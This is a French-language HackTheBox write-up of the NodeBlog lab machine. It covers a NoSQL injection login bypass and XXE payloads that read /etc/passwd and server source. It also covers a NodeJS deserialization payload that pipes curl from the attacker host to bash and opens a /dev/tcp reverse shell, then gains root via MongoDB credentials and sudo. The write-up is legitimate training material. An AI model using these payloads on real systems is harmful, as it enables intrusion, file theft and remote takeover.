---
description: >-
  NodeBlog HackTheBox Easy Linux machine writeup covering NoSQL Injection (Authentication Bypass), XXE File Read, NodeJS Deserialization Attack (IIFE abusing), and Mongo Database enumeration, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# NodeBlog HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/NodeBlog" %}

{% hint style="warning" %}
**Skills:**

* NoSQL Injection (Authentication Bypass)
* XXE File Read
* NodeJS Deserialization Attack (IIFE Abusing)
* Mongo Database Enumeration
{% endhint %}

## Reconnaissance

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2881).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.11.139
```

<figure><img src="../../../.gitbook/assets/image (2882).png" alt=""><figcaption></figcaption></figure>

Scan de la version des ports avec Nmap 22,5000

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,5000 10.10.11.139 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2883).png" alt=""><figcaption></figcaption></figure>

### Analyse du Port 5000 - Application NodeJS

<figure><img src="../../../.gitbook/assets/image (2884).png" alt=""><figcaption></figcaption></figure>

* Un panneau d'administration est découvert.
* L'utilisateur "admin" est valide.

<figure><img src="../../../.gitbook/assets/image (2885).png" alt=""><figcaption></figcaption></figure>

## Vulnerability NoSQL Injection (Bypass d'authentification)

Interception de la requête avec Burp Suite.

<figure><img src="../../../.gitbook/assets/image (2886).png" alt=""><figcaption></figcaption></figure>

Test des injections classiques :

```bash
username=admin&password[$ne]=toto
```

Cela ne fonctionne pas.

Conversion en JSON et modification du `Content-Type` en `application/json` :

```sql
{
  "user": "admin",
  "password": { "$ne": null }
}
```

Résultat : Authentification réussie !

<figure><img src="../../../.gitbook/assets/image (2887).png" alt=""><figcaption></figcaption></figure>

## Exploitation de la vulnérabilité XXE Injection

<figure><img src="../../../.gitbook/assets/image (2888).png" alt=""><figcaption></figcaption></figure>

Upload d'un fichier TXT : refusé, seuls les fichiers XML sont acceptés.

```
Hello this is a test
```

<figure><img src="../../../.gitbook/assets/image (2889).png" alt=""><figcaption></figcaption></figure>

Format requis :

```xml
<post>
    <title>Example Post</title>
    <description>Example Description</description>
    <markdown>Example Markdown</markdown>
</post>
```

<figure><img src="../../../.gitbook/assets/image (2890).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2892).png" alt=""><figcaption></figcaption></figure>

Envoi d'un fichier XML contenant une entité externe pour lire `/etc/passwd` :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ 
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<post>
    <title>Example Post</title>
    <description>Example Description</description>
    <markdown>&xxe;</markdown>
</post>
```

Résultat : Le contenu de `/etc/passwd` est affiché.

<figure><img src="../../../.gitbook/assets/image (2893).png" alt=""><figcaption></figcaption></figure>

* Découverte d'un utilisateur `admin`.

<figure><img src="../../../.gitbook/assets/image (2894).png" alt=""><figcaption></figcaption></figure>

Injection pour lire `/opt/blog/server.js` et identifier les identifiants stockés.

<figure><img src="../../../.gitbook/assets/image (2895).png" alt=""><figcaption></figcaption></figure>

```bash
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ 
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///opt/blog/server.js" >]>
<post>
    <title>Example Post</title>
    <description>Example Description</description>
    <markdown>&xxe;</markdown>
</post>
```

<figure><img src="../../../.gitbook/assets/image (2896).png" alt=""><figcaption></figcaption></figure>

## Exploitation de la désérialisation NodeJS

* Découverte d'une fonction qui désérialise les cookies de session.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2897).png" alt=""><figcaption></figcaption></figure></div>

Création d'un Payload:

{% code overflow="wrap" %}
```javascript
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('ping -c 1 10.10.14.61', function(error, stdout, stderr) { console.log(stdout) }); }()"}
```
{% endcode %}

Écoute du trafic ICMP avec :

```bash
tcpdump -i tun0 icmp -n
```

* Url Encode:

<figure><img src="../../../.gitbook/assets/{BAFDCE09-9711-4185-BB24-4A0E4DAC5F49}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
%7b%22%72%63%65%22%3a%22%5f%24%24%4e%44%5f%46%55%4e%43%24%24%5f%66%75%6e%63%74%69%6f%6e%28%29%7b%72%65%71%75%69%72%65%28%27%63%68%69%6c%64%5f%70%72%6f%63%65%73%73%27%29%2e%65%78%65%63%28%27%70%69%6e%67%20%2d%63%20%31%20%31%30%2e%31%30%2e%31%34%2e%32%38%27%2c%20%66%75%6e%63%74%69%6f%6e%28%65%72%72%6f%72%2c%20%73%74%64%6f%75%74%2c%20%73%74%64%65%72%72%29%20%7b%20%63%6f%6e%73%6f%6c%65%2e%6c%6f%67%28%73%74%64%6f%75%74%29%20%7d%29%3b%20%7d%28%29%22%7d
```
{% endcode %}

Construction d'une RCE via URL Encoding et injection dans les cookies.

<figure><img src="../../../.gitbook/assets/image (2899).png" alt=""><figcaption></figcaption></figure>

```bash
tcpdump -i tun0 icmp -n
```

<figure><img src="../../../.gitbook/assets/image (2900).png" alt=""><figcaption></figcaption></figure>

### RCE - Vulnerability Deserialization (nodejs)

Création d'un script de reverse shell `index.html` :

```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.61/443 0>&1
```

Démarrage d'un serveur HTTP :

```bash
python3 -m http.server 80
```

Mise en écoute :

```bash
nc -nlvp 443
```

#### Envoi de la charge utile :

{% code overflow="wrap" %}
```javascript
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://10.10.14.61 | bash', function(error, stdout, stderr) { console.log(stdout) }); }()"}
```
{% endcode %}

* Url Encode:

{% code overflow="wrap" %}
```
%7b%22%72%63%65%22%3a%22%5f%24%24%4e%44%5f%46%55%4e%43%24%24%5f%66%75%6e%63%74%69%6f%6e%28%29%7b%72%65%71%75%69%72%65%28%27%63%68%69%6c%64%5f%70%72%6f%63%65%73%73%27%29%2e%65%78%65%63%28%27%63%75%72%6c%20%68%74%74%70%3a%2f%2f%31%30%2e%31%30%2e%31%34%2e%36%31%20%7c%20%62%61%73%68%27%2c%20%66%75%6e%63%74%69%6f%6e%28%65%72%72%6f%72%2c%20%73%74%64%6f%75%74%2c%20%73%74%64%65%72%72%29%20%7b%20%63%6f%6e%73%6f%6c%65%2e%6c%6f%67%28%73%74%64%6f%75%74%29%20%7d%29%3b%20%7d%28%29%22%7d
```
{% endcode %}

Résultat : Accès shell obtenu.

<figure><img src="../../../.gitbook/assets/{CB6EA705-F2D9-4542-971F-3B1D69444078}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{FACA0D49-E8B1-4BC8-9B44-700ECB4257D2}.png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Mongo Database Enumeration

<figure><img src="../../../.gitbook/assets/image (2901).png" alt=""><figcaption></figcaption></figure>

Connexion à la base de données MongoDB (port 27017 ouvert) :

```bash
mongo
show dbs
use blog
show tables
db.users.find()
```

<figure><img src="../../../.gitbook/assets/{441FD16F-EA2F-475A-880B-885A5078D262}.png" alt="" width="563"><figcaption></figcaption></figure>

* user: admin
* password : IppsecSaysPleaseSubscribe

<figure><img src="../../../.gitbook/assets/{B0D869E1-98AD-45C8-A37A-0CD27A912A0D}.png" alt=""><figcaption></figcaption></figure>

### Sudo (ALL:ALL)

Vérification des privilèges sudo :

```bash
sudo -l
```

Résultat : l'utilisateur admin peut exécuter `sudo su` sans mot de passe.

<figure><img src="../../../.gitbook/assets/{2821239A-231F-4C9C-AA64-355C2E6C41C6}.png" alt=""><figcaption></figcaption></figure>

Passage en root :

```bash
sudo su
```

<figure><img src="../../../.gitbook/assets/{AB86238C-A02B-4D9F-994E-B6A19AF2CB61}.png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{0F6DAC41-586A-43A2-9397-BD19E9AE9317}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{69843223-DFF0-46EB-B85C-B1E9FB04275A}.png" alt="" width="338"><figcaption></figcaption></figure>
